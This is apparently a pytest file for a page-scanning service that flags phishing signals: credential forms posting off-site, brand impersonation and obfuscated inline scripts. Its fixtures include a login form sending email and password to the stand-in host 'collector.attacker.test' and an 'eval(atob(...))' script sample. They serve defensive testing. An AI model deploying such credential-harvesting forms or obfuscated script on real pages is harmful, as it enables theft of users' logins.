"""Focused tests for static page security signal integration."""

from app.services import static_page_security as service


def _fetch(html: str):
    """Return a minimal safe-fetch result without making a network request."""
    from app.services.safe_website_fetcher import FetchResult
    return FetchResult(
        requested_url="https://example.com/",
        final_url="https://example.com/",
        status_code=200,
        content_type="text/html",
        html=html,
        redirect_chain=(),
    )


def test_flags_sensitive_credentials_sent_to_an_external_domain(monkeypatch):
    html = """
    <title>Account sign in</title>
    <form action="https://collector.attacker.test/receive" method="post">
      <input type="email" name="email">
      <input type="password" name="password">
    </form>
    """
    monkeypatch.setattr(service, "fetch_public_html", lambda url: _fetch(html))

    result = service.inspect_public_page("https://example.com/")

    assert result.status == "available"
    assert any(
        item["category"] == "credential_form" and item["severity"] == "high"
        for item in result.findings
    )


def test_flags_password_form_with_correlated_domain_evidence(monkeypatch):
    html = '<form method="post"><input type="password" name="password"></form>'
    monkeypatch.setattr(service, "fetch_public_html", lambda url: _fetch(html))

    result = service.inspect_public_page(
        "https://example.com/",
        corroborated_domain=True,
    )

    assert any(
        item["category"] == "credential_form" and item["severity"] == "high"
        for item in result.findings
    )


def test_flags_untrusted_brand_claim_in_page_identity(monkeypatch):
    html = "<title>PayPal secure account</title><h1>PayPal login</h1>"
    monkeypatch.setattr(service, "fetch_public_html", lambda url: _fetch(html))

    result = service.inspect_public_page("https://example.com/")

    assert any(item["category"] == "brand_impersonation" for item in result.findings)


def test_does_not_flag_official_brand_domain_claim(monkeypatch):
    html = "<title>Microsoft account</title><h1>Microsoft login</h1>"
    fetched = _fetch(html)
    fetched = type(fetched)(
        requested_url=fetched.requested_url,
        final_url="https://www.microsoft.com/",
        status_code=fetched.status_code,
        content_type=fetched.content_type,
        html=fetched.html,
        redirect_chain=fetched.redirect_chain,
    )
    monkeypatch.setattr(service, "fetch_public_html", lambda url: fetched)

    result = service.inspect_public_page("https://www.microsoft.com/")

    assert not any(item["category"] == "brand_impersonation" for item in result.findings)


def test_flags_conflicting_protected_brand_claims_in_title_and_heading(monkeypatch):
    html = "<title>PayPal account</title><h1>Microsoft account</h1>"
    monkeypatch.setattr(service, "fetch_public_html", lambda url: _fetch(html))

    result = service.inspect_public_page("https://example.com/")

    assert any(item["category"] == "page_identity" for item in result.findings)


def test_detects_inline_obfuscation_patterns_without_execution(monkeypatch):
    html = "<script>eval(atob('Y29kZQ=='));</script>"
    monkeypatch.setattr(service, "fetch_public_html", lambda url: _fetch(html))

    result = service.inspect_public_page("https://example.com/")

    assert any(item["category"] == "script_obfuscation" for item in result.findings)


def test_ignores_external_scripts_and_ordinary_inline_scripts(monkeypatch):
    html = """
    <script src="https://cdn.example.net/app.js"></script>
    <script>const greeting = "hello";</script>
    """
    monkeypatch.setattr(service, "fetch_public_html", lambda url: _fetch(html))

    result = service.inspect_public_page("https://example.com/")

    assert not any(item["category"] == "script_obfuscation" for item in result.findings)


def test_fetch_failure_is_unavailable_not_a_phishing_finding(monkeypatch):
    monkeypatch.setattr(
        service,
        "fetch_public_html",
        lambda url: (_ for _ in ()).throw(service.SafeFetchError("blocked")),
    )

    result = service.inspect_public_page("https://example.com/")

    assert result.status == "unavailable"
    assert result.findings == ()
